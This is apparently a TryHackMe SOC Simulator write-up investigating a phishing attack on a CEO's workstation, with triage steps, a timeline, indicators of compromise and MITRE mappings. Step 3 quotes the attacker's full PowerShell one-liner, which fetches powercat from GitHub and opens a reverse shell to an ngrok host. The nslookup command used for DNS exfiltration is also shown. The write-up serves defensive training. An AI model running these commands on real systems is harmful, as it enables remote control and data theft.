# Alert 1025: Suspicious Parent Child Relationship

![platform](https://img.shields.io/badge/platform-TryHackMe%20SOC%20Simulator-212C42?style=for-the-badge)
![severity](https://img.shields.io/badge/severity-High-F39C12?style=for-the-badge)
![verdict](https://img.shields.io/badge/verdict-True%20Positive-D73A49?style=for-the-badge)
![escalation](https://img.shields.io/badge/escalation-Yes-D73A49?style=for-the-badge)
![MITRE](https://img.shields.io/badge/MITRE-T1048-6F42C1?style=for-the-badge)

🇬🇧 English · [🇷🇺 Русский](alert-1025-ru.md)

---

> **Summary.** On the CEO's computer (`win-3450`), PowerShell started `nslookup.exe` with a base64 subdomain of `haz4rdw4re.io`. This is how data from the `exfiltration` folder was sent out through DNS queries. The attack started with a phishing email carrying `ImportantInvoice-Febrary.zip`, which contained a shortcut with a fake extension, `invioce.pdf.lnk`. When it was opened, PowerShell downloaded powercat from GitHub and opened a reverse shell through `2.tcp.ngrok.io`. The alert was closed as True Positive with escalation.

## Contents

- [Step 1. Alert assignment](#step-1-alert-assignment)
- [Step 2. Alert triage](#step-2-alert-triage)
- [Step 3. Host logs](#step-3-host-logs)
- [Step 4. Where the archive came from](#step-4-where-the-archive-came-from)
- [Step 5. Attachment analysis](#step-5-attachment-analysis)
- [Step 6. How the DNS exfiltration worked](#step-6-how-the-dns-exfiltration-worked)
- [Step 7. Case report](#step-7-case-report)
- [Timeline](#timeline)
- [Indicators of compromise](#indicators-of-compromise)
- [Lessons learned](#lessons-learned)

---

## Step 1. Alert assignment

> **Task:** take ownership of the alert so nobody else works on it at the same time.

While I was working on the previous alert, many new alerts arrived, and the highest severity among them was High. I took the High alert that came in before all the other High ones: **1025**.

![Alert queue](screenshots/1025-01-alert-queue.png)

*Fig. 1. Alert queue*

![High alerts: Suspicious Parent Child Relationship](screenshots/1025-02-high-alerts.png)

*Fig. 2. High alerts: Suspicious Parent Child Relationship*

![Alert assigned to me](screenshots/1025-03-assigned.png)

*Fig. 3. Alert assigned to me*

## Step 2. Alert triage

> **Task:** read the alert and understand what triggered it.

The description says that a process with an uncommon parent-child relationship was started on the host.

![Alert details](screenshots/1025-04-alert-details.png)

*Fig. 4. Alert details*

| Field | Value |
|---|---|
| Time | 12/21/2026, 13:40:58 |
| Source | sysmon, event.code 1 (Process Create) |
| Host | win-3450 |
| Process | `nslookup.exe` (PID 5520) |
| Parent | `powershell.exe` (PID 3728) |
| Command line | `"C:\Windows\system32\nslookup.exe" UEsDBBQAAAAIANigLlfVU3cDIgAAAI.haz4rdw4re.io` |
| Working directory | `C:\Users\michael.ascot\downloads\exfiltration\` |

What I noticed:

- The host belongs to the CEO: according to the employee directory, `win-3450` is assigned to Michael Ascot. The CEO's computer may hold a lot of important information.
- `nslookup` is a standard utility for DNS queries, but here PowerShell started it, not the user.
- Instead of a normal name, its argument is a long subdomain `UEsDBBQAAAAIANigLlfVU3cDIgAAAI.haz4rdw4re.io`. As it turned out later, this is base64 data (see [step 6](#step-6-how-the-dns-exfiltration-worked)).
- The process was started from `downloads\exfiltration\`, a folder literally named after a MITRE ATT&CK tactic.

![Host win-3450 belongs to the CEO](screenshots/1025-05-employee-ceo.png)

*Fig. 5. Host win-3450 belongs to the CEO*

As a first step, I would kill the process on the victim's computer and continue the investigation.

## Step 3. Host logs

> **Task:** see what happened on the host, find the cause and confirm the hypothesis.

I found the computer in Kibana and went through all its events from 13:00 to the current time:

```kql
host.name : "win-3450"
```

![Events from host win-3450](screenshots/1025-06-elk-host-timeline.png)

*Fig. 6. Events from host win-3450*

The logs show a chain:

1. PowerShell makes a DNS query for `raw.githubusercontent.com`. This is not scanning: PowerShell resolves GitHub to download a script.

   ![DNS query for raw.githubusercontent.com](screenshots/1025-07-dns-github.png)

   *Fig. 7. DNS query for raw.githubusercontent.com*

2. The next DNS query is for `2.tcp.ngrok.io`, which clearly points to an attack: ngrok is a tunneling service that attackers use to receive incoming connections.

   ![DNS query for 2.tcp.ngrok.io](screenshots/1025-08-dns-ngrok.png)

   *Fig. 8. DNS query for 2.tcp.ngrok.io*

3. Explorer opens a file from the archive: `C:\Users\michael.ascot\AppData\Local\Temp\5\Temp1_ImportantInvoice-Febrary.zip\ImportantInvoice-Febrary\invioce.pdf.lnk`. The file has a fake `.pdf` extension, but it is actually a `.lnk` shortcut.

   ![Shortcut invioce.pdf.lnk from the archive](screenshots/1025-09-lnk-created.png)

   *Fig. 9. Shortcut invioce.pdf.lnk from the archive*

4. Right after that, Explorer starts PowerShell with this command:

   ```powershell
   powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1'); powercat -c 2.tcp.ngrok.io -p 19282 -e powershell"
   ```

   The command downloads powercat from GitHub, loads it into memory and connects to `2.tcp.ngrok.io:19282`, giving the attacker a PowerShell session. This is a **reverse shell**. The PowerShell logs show a large number of powercat commands and the line `Connection ... succeeded`: the connection was established.

   ![PowerShell logs: powercat and a successful connection](screenshots/1025-10-powershell-powercat.png)

   *Fig. 10. PowerShell logs: powercat and a successful connection*

At this point I would temporarily disconnect the CEO's computer from the network so the attacker could not download all the information.

## Step 4. Where the archive came from

> **Task:** find out how the archive got onto the computer.

The archive name `ImportantInvoice-Febrary.zip` looked strange. The first thing I checked was whether someone had sent an email with this archive:

```kql
recipient : "michael.ascot@tryhatme.com"
```

I found the email.

![Phishing email with the archive](screenshots/1025-11-phishing-email.png)

*Fig. 11. Phishing email with the archive*

| Field | Value |
|---|---|
| Time | 12/21/2026, 13:15:35 |
| Sender | `john[@]hatmakereurope[.]xyz` |
| Recipient | michael.ascot@tryhatme.com |
| Subject | FINAL NOTICE: Overdue Payment - Account Suspension Imminent |
| Attachment | ImportantInvoice-Febrary.zip |

The email puts clear psychological pressure on the victim to open the archive:

- the account is supposedly 30 days past due and will be suspended today;
- it threatens legal action if payment is not received within 24 hours;
- it demands to open the attached invoice "immediately".

## Step 5. Attachment analysis

> **Task:** check what is inside the archive.

The archive contains one file, `invioce.pdf`, but its type is Shortcut. It is a shortcut with a fake `.pdf` extension: the user thinks they are opening an invoice, but they actually run a command.

![Archive contents: a shortcut with a .pdf extension](screenshots/1025-12-zip-contents.png)

*Fig. 12. Archive contents: a shortcut with a .pdf extension*

I checked the file in the file analyzer built into SOC Simulator. The result: `Malicious`.

![File analyzer: Malicious](screenshots/1025-13-file-analysis.png)

*Fig. 13. File analyzer: Malicious*

After the file analysis it was obvious that this is 100% an attack.

## Step 6. How the DNS exfiltration worked

`nslookup` sends a DNS query asking "what is the IP of this name". The name in the query was:

```
UEsDBBQAAAAIANigLlfVU3cDIgAAAI.haz4rdw4re.io
```

- The host does not know the answer and asks the corporate DNS server. That server recursively asks the authoritative server for the `haz4rdw4re.io` zone, which is controlled by the attacker. This way the full name, including the subdomain, ends up in the attacker's logs.
- The subdomain is base64. Its beginning decodes to the bytes `50 4B 03 04` (`PK\x03\x04`), which is the signature of a ZIP archive. So the contents of the `exfiltration` folder were packed into an archive and sent out in DNS queries.
- One DNS label is limited to 63 characters, so the archive is split into chunks, and a separate `nslookup` is started for each chunk. The attacker collects the chunks and decodes them back into the archive.
- Outbound DNS is allowed almost everywhere, and the host does not connect to the attacker's IP directly, it only talks to the internal DNS server. This is why blocking by IP does not help here.

## Step 7. Case report

> **Task:** classify the alert, decide on escalation and document the results.

**Verdict: True Positive.** The CEO opened a malicious shortcut from a phishing email. After that, a reverse shell appeared on the host and data started leaking through DNS.

**Escalation: required.** The CEO's host is compromised, the attacker has an active reverse shell, and data exfiltration through DNS is confirmed.

**MITRE ATT&CK**

| Tactic | Technique |
|---|---|
| TA0001 Initial Access | [T1566.001 Phishing: Spearphishing Attachment](https://attack.mitre.org/techniques/T1566/001/) |
| TA0002 Execution | [T1204.002 User Execution: Malicious File](https://attack.mitre.org/techniques/T1204/002/) |
| TA0002 Execution | [T1059.001 Command and Scripting Interpreter: PowerShell](https://attack.mitre.org/techniques/T1059/001/) |
| TA0011 Command and Control | [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) |
| TA0010 Exfiltration | [T1048 Exfiltration Over Alternative Protocol](https://attack.mitre.org/techniques/T1048/) |

![MITRE ATT&CK: Exfiltration tactic, T1048](screenshots/1025-14-mitre-t1048.png)

*Fig. 14. T1048 Exfiltration Over Alternative Protocol in the MITRE ATT&CK matrix*

**Recommendations**

1. Isolate host `win-3450` from the network and kill the attacker's `powershell.exe` and `nslookup.exe` processes.
2. Block `2.tcp.ngrok.io` and `haz4rdw4re.io`. Do not block GitHub IPs: they are shared addresses of the service.
3. Block the sender `john@hatmakereurope.xyz` and the domain `hatmakereurope.xyz` on the email gateway, and delete the email from the CEO's mailbox.
4. Reset the password of the `michael.ascot` account.
5. Find out what data was in the `downloads\exfiltration\` folder.
6. Check whether other hosts contacted `haz4rdw4re.io` or `ngrok.io` and whether other employees received emails from `hatmakereurope.xyz`.

---

## Timeline

| Time | Source | Event |
|---|---|---|
| 13:15:35 | email | Email from john@hatmakereurope.xyz with ImportantInvoice-Febrary.zip delivered to the CEO |
| 13:35:42 | sysmon | Outlook saved ImportantInvoice-Febrary.zip |
| 13:35:45 | sysmon | PowerShell DNS query for raw.githubusercontent.com |
| 13:35:46 | sysmon | PowerShell DNS query for 2.tcp.ngrok.io |
| 13:35:53 | sysmon | Explorer opened invioce.pdf.lnk from the archive |
| 13:35:54 | sysmon | Explorer started PowerShell: powercat download and connection to 2.tcp.ngrok.io:19282 |
| 13:35:57 | powershell | powercat: connection established |
| 13:40:58 | sysmon | PowerShell started nslookup with data in a subdomain of haz4rdw4re.io |

Times are taken from the alert queue. Kibana shows the same events three hours later because it converts time to the browser's time zone.

## Indicators of compromise

| Type | Value | Context |
|---|---|---|
| Email | `john[@]hatmakereurope[.]xyz` | Sender of the phishing email |
| Domain | `hatmakereurope[.]xyz` | Sender domain |
| File | `ImportantInvoice-Febrary.zip` | Email attachment |
| File | `invioce.pdf.lnk` | Shortcut with a fake extension |
| MD5 | `ed1dc2d678743fcbedf0d743e27d0362` | invioce.pdf |
| SHA-1 | `1515b10b441acf4e789cc37eaf979bb576157d83` | invioce.pdf |
| SHA-256 | `50e5bf8361df2442546f21e08b1561273f4ccc610258f622ac1a4b8ebf0a0386` | invioce.pdf |
| URL | `hxxps://raw[.]githubusercontent[.]com/besimorhino/powercat/master/powercat.ps1` | powercat download |
| Domain:port | `2.tcp.ngrok[.]io:19282` | Reverse shell |
| Domain | `haz4rdw4re[.]io` | DNS exfiltration receiver |

## Lessons learned

- At first I thought `nslookup` was scanning DNS. In fact, the long base64 subdomain was a sign of DNS exfiltration: the data goes out inside the DNS queries themselves.
- The DNS query for `raw.githubusercontent.com` was not scanning but the powercat download. A DNS query for `2.tcp.ngrok.io` is not a connection by itself: the PowerShell logs confirmed the connection.
- At first I wanted to block the IPs that `raw.githubusercontent.com` resolved to. They are shared GitHub addresses, just like the bit.ly IP in the previous case: block the specific URL or the attacker's domain instead.
- At first I picked T1567 Exfiltration Over Web Service, but it is about cloud services and file sharing. Here the data went out over DNS, so T1048 fits.
- I did not check the scope (other hosts, other emails, the similar High alerts 1026–1034 in the same minute). Next time I should do it before closing the alert.
